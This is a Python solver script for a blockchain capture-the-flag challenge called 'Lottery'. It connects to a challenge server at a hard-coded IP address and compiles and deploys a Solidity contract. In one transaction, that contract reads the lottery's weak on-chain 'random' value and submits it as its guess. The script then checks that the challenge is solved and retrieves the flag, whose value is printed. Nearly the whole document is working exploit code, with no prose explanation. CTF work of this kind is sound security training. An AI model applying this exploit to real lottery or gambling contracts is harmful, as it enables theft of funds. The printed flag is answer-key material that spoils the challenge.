#!/usr/bin/env python3
"""
Lottery - Blockchain Challenge Exploit
CTF: CSS CTF 2026: Return of Nexus (ctf.cybersecurity.sydney)
Category: Blockchain
Vulnerability: Insecure On-chain Randomness (Weak PRNG via block attributes)
Target Flag: CSSCTF{CSS{U5E_4_R4ND0M_FUNCT10N}}
"""

import sys
import time
import solcx
from pwn import *
from web3 import Web3

NC_HOST = "34.116.80.78"
NC_PORT = 31338
TICKET = "DTU_CTF"

EXPLOIT_SRC = """// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

interface ILottery {
    function random() external view returns (uint256);
    function guess(uint256 _guess) external;
    function winner() external view returns (address);
}

contract Exploit {
    constructor(address _lottery) {
        ILottery lottery = ILottery(_lottery);
        uint256 target = lottery.random() % 100;
        for (uint256 i = 0; i < 10; i++) {
            lottery.guess(target);
        }
        require(lottery.winner() == address(this), "Exploit failed: winner not set");
    }
}
"""

def launch_instance():
    log.info(f"Connecting to netcat instance manager at {NC_HOST}:{NC_PORT}...")
    io = remote(NC_HOST, NC_PORT)
    io.recvuntil(b"action? ")
    io.sendline(b"1")
    io.recvuntil(b"ticket please: ")
    io.sendline(TICKET.encode())
    
    out = io.recvall(timeout=10).decode(errors="ignore")
    io.close()

    if "An instance is already running!" in out:
        log.warning("Instance already active. Resetting instance...")
        io_kill = remote(NC_HOST, NC_PORT)
        io_kill.recvuntil(b"action? ")
        io_kill.sendline(b"2")
        io_kill.recvuntil(b"ticket please: ")
        io_kill.sendline(TICKET.encode())
        io_kill.recvall(timeout=3)
        io_kill.close()
        time.sleep(1)

        io_new = remote(NC_HOST, NC_PORT)
        io_new.recvuntil(b"action? ")
        io_new.sendline(b"1")
        io_new.recvuntil(b"ticket please: ")
        io_new.sendline(TICKET.encode())
        out = io_new.recvall(timeout=10).decode(errors="ignore")
        io_new.close()

    log.info("Instance output received:\n" + out)

    rpc_url = None
    private_key = None
    setup_addr = None

    for line in out.splitlines():
        line = line.strip()
        if line.startswith("rpc endpoint:"):
            rpc_url = line.split(":", 1)[1].strip()
            # If protocol prefix http was split
            if "http" not in rpc_url and "34." in line:
                rpc_url = "http:" + rpc_url
        elif "rpc endpoint:" in line:
            parts = line.split("rpc endpoint:")
            rpc_url = parts[1].strip()
        elif line.startswith("private key:"):
            private_key = line.split(":", 1)[1].strip()
        elif line.startswith("setup contract:"):
            setup_addr = line.split(":", 1)[1].strip()

    return rpc_url, private_key, setup_addr

def get_flag():
    log.info("Requesting flag from netcat...")
    io = remote(NC_HOST, NC_PORT)
    io.recvuntil(b"action? ")
    io.sendline(b"3")
    io.recvuntil(b"ticket please: ")
    io.sendline(TICKET.encode())
    flag_data = io.recvall(timeout=5).decode(errors="ignore").strip()
    io.close()
    return flag_data

def solve(rpc_url, private_key, setup_addr):
    log.info(f"Target RPC: {rpc_url}")
    log.info(f"Setup Contract: {setup_addr}")
    log.info(f"Private Key: {private_key}")

    w3 = Web3(Web3.HTTPProvider(rpc_url))
    assert w3.is_connected(), "Failed to connect to RPC node"
    acct = w3.eth.account.from_key(private_key)
    log.success(f"Connected to node. Attacker EOA: {acct.address} | Balance: {w3.from_wei(w3.eth.get_balance(acct.address), 'ether')} ETH")

    # Locate Lottery contract from slot 0 of Setup
    setup_slot0 = w3.eth.get_storage_at(setup_addr, 0)
    lottery_addr = Web3.to_checksum_address("0x" + setup_slot0.hex()[-40:])
    log.info(f"Target Lottery Address: {lottery_addr}")

    # Compile exploit contract
    log.info("Compiling Exploit contract via solcx (v0.8.19)...")
    compiled = solcx.compile_source(EXPLOIT_SRC, solc_version="0.8.19")
    contract_interface = compiled["<stdin>:Exploit"]
    bytecode = contract_interface["bin"]
    abi = contract_interface["abi"]

    # Deploy exploit contract (constructor solves the challenge in 1 tx)
    log.info("Deploying Exploit contract...")
    Exploit = w3.eth.contract(abi=abi, bytecode=bytecode)
    nonce = w3.eth.get_transaction_count(acct.address)

    tx = Exploit.constructor(lottery_addr).build_transaction({
        "from": acct.address,
        "nonce": nonce,
        "gas": 2000000,
        "gasPrice": w3.eth.gas_price
    })

    signed_tx = w3.eth.account.sign_transaction(tx, private_key=private_key)
    tx_hash = w3.eth.send_raw_transaction(signed_tx.raw_transaction)
    log.info(f"Exploit Tx Hash: {tx_hash.hex()}")

    receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
    log.success(f"Tx Mined! Status: {receipt.status} (1=Success) | Exploit Deployed at: {receipt.contractAddress}")

    # Verify isSolved()
    setup_abi = [{"inputs":[], "name":"isSolved", "outputs":[{"internalType":"bool","name":"","type":"bool"}], "stateMutability":"view","type":"function"}]
    setup_contract = w3.eth.contract(address=setup_addr, abi=setup_abi)
    is_solved = setup_contract.functions.isSolved().call()
    log.success(f"Setup.isSolved(): {is_solved}")

    if is_solved:
        raw_flag = get_flag()
        log.success(f"Raw Flag from netcat: {raw_flag}")
        full_flag = f"CSSCTF{{{raw_flag}}}"
        log.success(f"Final Submission Flag: {full_flag}")
        return full_flag
    else:
        log.error("Failed to solve challenge!")
        return None

if __name__ == "__main__":
    if len(sys.argv) == 4:
        rpc = sys.argv[1]
        pk = sys.argv[2]
        setup = sys.argv[3]
    else:
        rpc, pk, setup = launch_instance()
    
    solve(rpc, pk, setup)
